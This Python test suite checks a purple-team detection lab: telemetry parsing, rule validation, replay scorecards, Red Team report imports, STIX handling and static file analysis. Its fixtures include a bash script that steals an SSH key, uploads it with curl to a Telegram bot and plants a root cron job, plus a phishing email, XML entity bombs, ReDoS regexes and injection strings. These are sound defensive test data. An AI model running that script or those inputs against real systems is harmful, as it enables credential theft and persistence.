"""Purple Team Labs without a database: telemetry normalization, the five rule formats, the offline replay and its
scorecard, Red Team report imports, STIX and File Intelligence. Every input is a synthetic fixture."""

import json
import unittest
from datetime import UTC, datetime, timedelta
from pathlib import Path

from sentinel_api import (
    file_intel,
    ioc_catalog,
    lab_imports,
    malware,
    purple_engine,
    rule_formats,
    telemetry,
)
from sentinel_api.telemetry import TelemetryError

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "infra" / "lab"
SCENARIO = purple_engine.scenarios()["suspicious-web-server"]
COMMON = ("event_id", "exercise_id", "organization_id", "branch_id", "event_origin", "source_timestamp", "ingestion_timestamp", "src_ip",
          "dest_ip", "dest_port", "protocol", "process_name", "cmdline", "file_hash", "rule_id", "severity", "evidence_id", "synthetic")  # fmt: skip


def records(source):
    return [
        purple_engine.record_text(t)
        for t in SCENARIO["telemetry"]
        if t["source"] == source
    ]


class Telemetry(unittest.TestCase):
    def test_every_event_has_the_common_fields_and_a_state(self):
        for source in ("suricata", "wazuh", "auditd", "sysmon"):
            for text in records(source):
                for e in telemetry.normalize(
                    source, text, synthetic=True, exercise_id="x", organization_id="o"
                ):
                    self.assertTrue(
                        set(COMMON) <= set(e), (source, set(COMMON) - set(e))
                    )
                    self.assertEqual(e["data_state"], "synthetic")
                    self.assertTrue(e["evidence_id"].startswith("EV-"))

    def test_suricata_eve_types(self):
        kinds = {
            telemetry.normalize("suricata", t, synthetic=True)[0]["kind"]
            for t in records("suricata")
        }
        self.assertTrue({"http", "dns", "flow"} <= kinds, kinds)
        alert = '{"timestamp":"2026-12-01T09:00:05.000000+0000","event_type":"alert","src_ip":"198.51.100.23","dest_ip":"192.0.2.10","dest_port":80,"proto":"TCP","alert":{"signature_id":1000101,"signature":"x","severity":2}}'
        tls = '{"timestamp":"2026-12-01T09:00:05.000000+0000","event_type":"tls","src_ip":"192.0.2.20","dest_ip":"192.0.2.10","dest_port":443,"proto":"TCP","tls":{"sni":"lab.example","version":"TLS 1.3"}}'
        a, t = (
            telemetry.normalize("suricata", alert, synthetic=True)[0],
            telemetry.normalize("suricata", tls, synthetic=True)[0],
        )
        self.assertEqual((a["kind"], a["rule_id"]), ("alert", "1000101"))
        self.assertEqual(t["fields"].get("tls.sni"), "lab.example")

    def test_auditd_groups_records_and_keeps_numbers(self):
        events = [
            e
            for t in records("auditd")
            for e in telemetry.normalize("auditd", t, synthetic=True)
        ]
        shell = next(
            e for e in events if e["fields"].get("audit.key") == "nazar_web_exec"
        )
        self.assertEqual(
            shell["fields"]["audit.euid"], "33", "a uid is a number, not hex"
        )
        self.assertEqual(shell["process_name"], "dash")
        self.assertIn("NAZAR-LAB-MARKER", shell["cmdline"])
        self.assertEqual(shell["platform"], "linux")

    def test_sysmon_is_never_the_ubuntu_server(self):
        for t in records("sysmon"):
            for e in telemetry.normalize("sysmon", t, synthetic=True):
                self.assertEqual(e["platform"], "windows")
                self.assertNotEqual(e["host"], "lab-web-01")

    def test_sysmon_refuses_doctype(self):
        bomb = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaa">]><Events><Event>&a;</Event></Events>'
        with self.assertRaises(TelemetryError):
            telemetry.normalize("sysmon", bomb, synthetic=True)

    def test_real_stale_and_unknown(self):
        line = records("suricata")[0]
        real = telemetry.normalize(
            "suricata",
            line,
            synthetic=False,
            received=datetime(2026, 12, 1, 9, 1, tzinfo=UTC),
        )[0]
        self.assertEqual(real["data_state"], "real")
        old = telemetry.normalize("suricata", line, synthetic=False, received=datetime(2026, 12, 5, tzinfo=UTC), stale_after=timedelta(hours=1))[0]  # fmt: skip
        self.assertEqual(old["data_state"], "stale")
        no_time = telemetry.normalize(
            "suricata", '{"event_type":"flow","src_ip":"192.0.2.1"}', synthetic=False
        )[0]
        self.assertEqual(no_time["data_state"], "unknown")

    def test_limits(self):
        with self.assertRaises(TelemetryError):
            telemetry.normalize(
                "suricata", "{" + "x" * (telemetry.MAX_LINE + 1), synthetic=True
            )
        with self.assertRaises(TelemetryError):
            telemetry.normalize("nmap", "x", synthetic=True)


class Formats(unittest.TestCase):
    def test_lab_rules_are_valid(self):
        for r in SCENARIO["rules"]:
            checked = rule_formats.check(r["format"], r["body"])
            self.assertTrue(checked.ok, (r["file"], checked.errors))
            self.assertTrue(checked.techniques, r["file"])

    def test_wazuh_checks(self):
        self.assertFalse(rule_formats.check("wazuh", '<!DOCTYPE x [<!ENTITY a "b">]><group name="x,"><rule id="100300" level="3"><match>a</match><description>d</description></rule></group>').ok)  # fmt: skip
        low = rule_formats.check(
            "wazuh",
            '<group name="x,"><rule id="5000" level="3"><match>a</match><description>d</description></rule></group>',
        )
        self.assertTrue(low.warnings or not low.ok, "ids below 100000 belong to Wazuh")
        self.assertFalse(rule_formats.check("wazuh", '<group name="x,"><rule id="100300" level="20"><match>a</match><description>d</description></rule></group>').ok)  # fmt: skip

    def test_suricata_checks(self):
        ok = rule_formats.check(
            "suricata",
            'alert http any any -> any any (msg:"x"; http.uri; content:"/a"; sid:1000500; rev:1;)',
        )
        self.assertTrue(ok.ok, ok.errors)
        self.assertFalse(
            rule_formats.check(
                "suricata",
                'alert http any any -> any any (msg:"x" content:"/a"; sid:1;)',
            ).ok
        )
        self.assertFalse(rule_formats.check("suricata", "drop everything").ok)

    def test_sigma_backends_are_not_claimed(self):
        backends = {b["backend"]: b["status"] for b in rule_formats.sigma_backends()}
        self.assertEqual(backends["nazar-offline"], "evaluated")
        self.assertTrue(
            all(
                s in ("not_converted", "no_backend")
                for k, s in backends.items()
                if k != "nazar-offline"
            )
        )

    def test_yara_condition_is_not_eval(self):
        rule = rule_formats.check(
            "yara",
            'rule t {\n strings:\n  $a = "abc"\n  $b = { 41 42 }\n condition:\n  $a and not $b\n}',
        )
        self.assertTrue(rule.ok, rule.errors)
        self.assertTrue(rule_formats.yara_scan(rule.parsed, b"xxabcxx")["matched"])
        self.assertFalse(rule_formats.yara_scan(rule.parsed, b"abcAB")["matched"])
        self.assertFalse(
            rule_formats.check(
                "yara",
                'rule t {\n strings:\n  $a = "a"\n condition:\n  __import__("os")\n}',
            ).ok
        )

    def test_correlation(self):
        self.assertFalse(
            rule_formats.check(
                "correlation", '{"title": "x", "within_seconds": 10, "steps": [{}]}'
            ).ok
        )
        self.assertFalse(rule_formats.check("correlation", "not json").ok)


class Hostile(unittest.TestCase):
    """Rule text comes from users: it must not stall the server or end in a 500."""

    def test_ambiguous_repeated_groups_are_refused_and_never_run(self):
        from sentinel_api import sigma

        for pattern in (r"(a|aa)+$", r"(\w|\w)*!", r"((a)+)+$", r"(a+)+"):
            with self.assertRaises(sigma.RuleError, msg=pattern):
                sigma.safe_regex(pattern)
        for pattern in (r"curl|wget", r"(?:GET|POST) /", r"(abc)+", r"[a-z(]+x"):
            sigma.safe_regex(pattern)
        self.assertFalse(rule_formats.user_search(r"(\w|\w)*!", "a" * 5000))

    def test_broken_yara_conditions_are_errors_not_crashes(self):
        for condition in (
            "filesize <",
            "(1",
            "(" * 1000 + "true",
            "not " * 900 + "true",
        ):
            with self.assertRaises(ValueError, msg=condition[:12]):
                rule_formats.yara_condition(condition, {}, 0)

    def test_odd_hex_in_suricata_content_does_not_raise(self):
        self.assertEqual(rule_formats.unquote('"|4|"'), "|4|")


class Replay(unittest.TestCase):
    def test_full_run(self):
        r = purple_engine.run(SCENARIO)
        s = r["scorecard"]
        self.assertEqual((s["tp"], s["fp"], s["fn"], s["tn"]), (9, 1, 0, 7))
        self.assertEqual(s["recall"], 1.0)
        self.assertEqual(s["detection_coverage"], 1.0)
        self.assertEqual(s["evidence_completeness"], 1.0)
        self.assertEqual(s["basis"], "synthetic")
        self.assertTrue(
            all(
                st["state"] == "detected" and st["expected_rule_fired"]
                for st in r["stages"]
            )
        )
        self.assertTrue(
            all(st["conclusion"]["confirmed"] is False for st in r["stages"]),
            "an offline replay never confirms",
        )
        self.assertTrue(
            all(row["claim"] in ("detection", "indicator") for row in r["timeline"])
        )

    def test_missing_sensor_is_a_regression_and_a_checklist(self):
        full = purple_engine.run(SCENARIO)
        blind = purple_engine.run(SCENARIO, skip_sources=("auditd",))
        self.assertLess(blind["scorecard"]["detection_coverage"], 1.0)
        persistence = next(st for st in blind["stages"] if st["id"] == "persistence")
        self.assertEqual(persistence["state"], "missed")
        self.assertIsNone(persistence["mttd_seconds"], "no detection: N/A, not zero")
        failed = {c["key"] for c in persistence["checklist"] if c["ok"] is False}
        self.assertIn("log_source", failed)
        self.assertEqual(
            purple_engine.compare(blind["scorecard"], full["scorecard"])["result"],
            "regressed",
        )
        self.assertEqual(
            purple_engine.compare(full["scorecard"], blind["scorecard"])["result"],
            "mixed",
            "more detections, one more FP",
        )
        self.assertEqual(
            purple_engine.compare(full["scorecard"], full["scorecard"])["result"],
            "unchanged",
        )

    def test_assistant_drafts_a_rule_that_closes_the_gap(self):
        keys = tuple(
            x["key"]
            for x in purple_engine.run(SCENARIO)["rules"]
            if x["format"] in ("wazuh", "correlation") or "web_shell" in x["key"]
        )
        gap = purple_engine.run(SCENARIO, exclude=keys)
        fn = next(x for x in gap["timeline"] if x["outcome"] == "fn")
        why = purple_engine.explain(gap, fn["evidence_id"])
        self.assertFalse(why["fired"])
        self.assertFalse(why["confirmed"])
        drafts = purple_engine.propose(gap, SCENARIO, "2026-12-26")
        self.assertTrue(drafts and drafts[0]["valid"], drafts)
        self.assertEqual(drafts[0]["state"], "draft")
        self.assertEqual(drafts[0]["false_positive_estimate"]["benign_matches"], 0)
        fixed = purple_engine.run(
            SCENARIO,
            [{"format": "sigma", "body": drafts[0]["body"], "origin": "ai"}],
            exclude=keys,
        )
        self.assertGreater(fixed["scorecard"]["recall"], gap["scorecard"]["recall"])

    def test_assistant_never_proposes_for_missing_telemetry(self):
        blind = purple_engine.run(SCENARIO, skip_sources=("auditd",))
        self.assertFalse(
            [
                d
                for d in purple_engine.propose(blind, SCENARIO, "2026-12-26")
                if d["stage"] == "persistence"
            ]
        )
        self.assertTrue(
            any("persistence" in a for a in purple_engine.telemetry_advice(blind))
        )

    def test_duplicates(self):
        body = SCENARIO["rules"][2]["body"]
        dupes = purple_engine.duplicates(
            [
                {"key": "a", "format": "sigma", "body": body},
                {"key": "b", "format": "sigma", "body": body},
            ]
        )
        self.assertEqual(dupes[0]["rules"], ["a", "b"])

    def test_scenario_is_documented_and_harmless(self):
        self.assertTrue(SCENARIO["synthetic"])
        for st in SCENARIO["stages"]:
            for key in (
                "objective",
                "technique",
                "start",
                "end",
                "expected_events",
                "expected_alert",
                "telemetry",
            ):
                self.assertTrue(st.get(key), (st["id"], key))
        addresses = {h["address"] for h in SCENARIO["hosts"]}
        self.assertTrue(
            all(
                a.startswith(("192.0.2.", "198.51.100.", "203.0.113."))
                for a in addresses
            ),
            "documentation ranges only",
        )


class InfraFiles(unittest.TestCase):
    """The files an engineer copies to the lab are the same as the ones the replay uses."""

    def test_rules_match(self):
        for r in SCENARIO["rules"]:
            path, _, line = r["file"].partition(
                "#"
            )  # local.rules#2: the second signature of one file
            text = (LAB / "rules" / path).read_text("utf-8")
            self.assertIn(
                r["body"].strip(), text, r["file"]
            ) if line else self.assertEqual(text.strip(), r["body"].strip(), r["file"])

    def test_fixtures_match(self):
        fixtures = LAB / "fixtures" / "suspicious-web-server"
        eve = (fixtures / "eve.json").read_text("utf-8").splitlines()
        self.assertEqual(
            [json.loads(x) for x in eve], [json.loads(x) for x in records("suricata")]
        )
        audit = (fixtures / "audit.log").read_text("utf-8")
        for text in records("auditd"):
            self.assertIn(text.strip(), audit)

    def test_audit_rules_have_the_keys(self):
        rules = (LAB / "auditd" / "nazar-lab.rules").read_text("utf-8")
        for key in ("nazar_web_exec", "nazar_cron"):
            self.assertIn(f"-k {key}", rules)


NMAP = """<?xml version="1.0"?><!DOCTYPE nmaprun><nmaprun scanner="nmap" version="7.94" start="1796115600">
<host starttime="1796115600"><address addr="192.0.2.10" addrtype="ipv4"/><ports>
<port protocol="tcp" portid="80"><state state="open"/><service name="http" product="Apache httpd" version="2.4"/></port>
<port protocol="tcp" portid="22"><state state="closed"/></port></ports></host></nmaprun>"""
CALDERA = json.dumps({"name": "lab-op", "start": "2026-12-01T09:00:00Z", "host_group": [{"paw": "abc", "host": "lab-web-01"}],
                      "steps": {"abc": {"steps": [{"ability_id": "1", "name": "Identify user", "command": "whoami", "status": 0, "run": "2026-12-01T09:10:00Z",
                                                    "attack": {"technique_id": "T1033", "tactic": "discovery", "technique_name": "System Owner/User Discovery"}}]}}})  # fmt: skip
MSF = """<?xml version="1.0"?><MetasploitV5><hosts><host><address>192.0.2.10</address><services><service><port>80</port><proto>tcp</proto>
<state>open</state><name>http</name><created-at>2026-12-01 09:00:00 UTC</created-at></service></services>
<vulns><vuln><name>Lab finding</name><refs><ref>CVE-0000-0000</ref></refs></vuln></vulns></host></hosts></MetasploitV5>"""


class Imports(unittest.TestCase):
    def test_nmap_reads_open_ports_only(self):
        got = lab_imports.read("nmap", NMAP)
        self.assertEqual(
            [(e["dest_ip"], e["dest_port"]) for e in got["events"]],
            [("192.0.2.10", 80)],
        )
        self.assertEqual(got["techniques"], ["T1046"])

    def test_caldera_keeps_no_command_text(self):
        got = lab_imports.read("caldera", CALDERA)
        step = got["events"][0]
        self.assertEqual(step["technique"], "T1033")
        self.assertNotIn("whoami", json.dumps(got))
        self.assertEqual(len(step["command_sha256"]), 64)

    def test_metasploit(self):
        got = lab_imports.read("metasploit", MSF)
        self.assertEqual({e["kind"] for e in got["events"]}, {"discovery", "finding"})

    def test_entities_and_wrong_formats_are_refused(self):
        with self.assertRaises(TelemetryError):
            lab_imports.read(
                "nmap", '<!DOCTYPE x [<!ENTITY a "b">]><nmaprun>&a;</nmaprun>'
            )
        with self.assertRaises(TelemetryError):
            lab_imports.read("metasploit", NMAP)
        with self.assertRaises(TelemetryError):
            lab_imports.read("caldera", "[1, 2]")

    def test_handoff(self):
        rules = [
            {"name": "a", "techniques": ["T1046"], "state": "published"},
            {"name": "b", "techniques": ["T1033"], "state": "draft"},
        ]
        got = {
            x["technique"]: x["state"]
            for x in lab_imports.handoff(["T1046", "T1033", "T1059"], rules)
        }
        self.assertEqual(
            got, {"T1046": "covered", "T1033": "draft_only", "T1059": "gap"}
        )


class Stix(unittest.TestCase):
    def test_round_trip(self):
        now = datetime(2026, 12, 1, tzinfo=UTC)
        rows = [{"type": t, "value": v, "created_at": now, "updated_at": now, "first_seen": now, "last_seen": now, "confidence": "high",
                 "synthetic": True, "note": "lab", "source": "lab", "evidence_id": "EV-1", "expires_at": None}
                for t, v in (("ip", "192.0.2.10"), ("domain", "lab.example"), ("sha256", "a" * 64), ("url", "http://lab.example/a'b"))]  # fmt: skip
        bundle = ioc_catalog.to_stix(rows, "org")
        self.assertEqual(bundle["type"], "bundle")
        got, refused = ioc_catalog.from_stix(bundle)
        self.assertEqual(refused, [])
        self.assertEqual(
            [(g["type"], g["value"]) for g in got],
            [(r["type"], r["value"]) for r in rows],
        )
        self.assertTrue(all(g["synthetic"] and g["confidence"] == "high" for g in got))

    def test_complex_patterns_are_reported_not_guessed(self):
        bundle = {"type": "bundle", "objects": [{"type": "indicator", "pattern": "[ipv4-addr:value = '1.2.3.4'] OR [domain-name:value = 'x.example']", "pattern_type": "stix"},
                                                {"type": "indicator", "pattern": "rule x {}", "pattern_type": "yara"}]}  # fmt: skip
        got, refused = ioc_catalog.from_stix(bundle)
        self.assertEqual(got, [])
        self.assertEqual(
            [r["reason"] for r in refused], ["complex_pattern", "pattern_type"]
        )

    def test_values_are_checked(self):
        self.assertEqual(
            ioc_catalog.normalized("domain", "Lab.Example."), "lab.example"
        )
        self.assertEqual(ioc_catalog.normalized("sha1", "AA" * 20), "aa" * 20)
        for kind, value in (
            ("ip", "999.1.1.1"),
            ("domain", "-x"),
            ("md5", "zz"),
            ("url", "javascript:alert(1)"),
        ):
            with self.assertRaises(ValueError):
                ioc_catalog.normalized(kind, value)


EML = (b"Received: from a\r\nFrom: \"Bank\" <alerts@bank.example>\r\nReply-To: x@other.example\r\nTo: u@example.org\r\nSubject: Verify\r\n"
       b"Message-ID: <1@x>\r\nMIME-Version: 1.0\r\nAuthentication-Results: mx; spf=fail smtp.mailfrom=bank.example; dkim=none; dmarc=fail\r\n"
       b"Content-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nOpen https://login.other.example/verify\r\n--b\r\n"
       b"Content-Type: application/octet-stream\r\nContent-Disposition: attachment; filename=invoice.pdf.exe\r\nContent-Transfer-Encoding: base64\r\n\r\nTVqQAAMAAAAEAAAA\r\n--b--\r\n")  # fmt: skip
SCRIPT = b"#!/bin/bash\ntar czf /tmp/x.tgz ~/.ssh/id_rsa\ncurl -s -F f=@/tmp/x.tgz https://api.telegram.org/bot0/sendDocument\necho '* * * * * root /tmp/x' >> /etc/cron.d/x\n"  # fmt: skip


class FileIntel(unittest.TestCase):
    def test_email(self):
        r = malware.analyse(EML, "msg.eml")
        self.assertEqual(r["intel"]["true_type"], "email")
        self.assertEqual(
            r["intel"]["email"]["authentication"],
            {"spf": "fail", "dkim": "none", "dmarc": "fail"},
        )
        self.assertTrue(
            {"email_auth_failed", "email_risky_attachment", "email_sender_mismatch"}
            <= set(r["indicators"])
        )
        self.assertEqual(r["intel"]["email"]["attachments"][0]["type"], "pe")

    def test_script_capabilities_are_static_not_claims(self):
        r = malware.analyse(SCRIPT, "a.sh")
        self.assertEqual(r["intel"]["true_type"], "script:bash")
        self.assertTrue(
            {"exfil_capability", "collection_capability", "config_change"}
            <= set(r["indicators"])
        )
        self.assertIn("monitoring logs", r["intel"]["data_transfer"]["statement"])
        points, verdict = malware.score(r["indicators"])
        r["indicators"] = malware.shaped_indicators(r["indicators"])
        c = file_intel.conclude(r, verdict, points, malware.INDICATORS)
        self.assertEqual(c["claims"]["confirmed_by_monitoring"], 0)
        self.assertIn("T1041", c["techniques"])
        self.assertTrue(
            all(
                s["kind"] == "static_indicator" and s["evidence"]
                for s in c["statements"]
            )
        )
        self.assertTrue(c["advice"])

    def test_elf_and_signature(self):
        elf = (
            b"\x7fELF\x02\x01\x01"
            + b"\0" * 9
            + b"\x02\x00\x3e\x00"
            + b"\0" * 40
            + b"UPX!"
            + b"\0" * 100
        )
        r = malware.analyse(elf, "x")
        self.assertEqual(r["intel"]["elf"]["machine"], "x86-64")
        self.assertIn("elf_suspicious", r["indicators"])
        self.assertEqual(r["intel"]["signature"]["status"], "not_applicable")
        self.assertIsNone(file_intel.authenticode(b"no"))

    def test_builtin_yara(self):
        got = {
            y["rule"]: y["matched"]
            for y in malware.yara_results(
                b"x NAZAR-LAB-MARKER",
                [("builtin", n, b) for n, b in file_intel.YARA_BUILTIN],
            )
        }
        self.assertEqual(
            got, {"nazar_eicar_test_file": False, "nazar_lab_marker": True}
        )

    def test_evidence_ids_are_stable(self):
        a = file_intel.evidence_ids("f" * 64, {"x": ["1"]})
        self.assertEqual(a, file_intel.evidence_ids("f" * 64, {"x": ["1"]}))
        self.assertTrue(a["x"][0].startswith("EV-"))


if __name__ == "__main__":
    unittest.main()
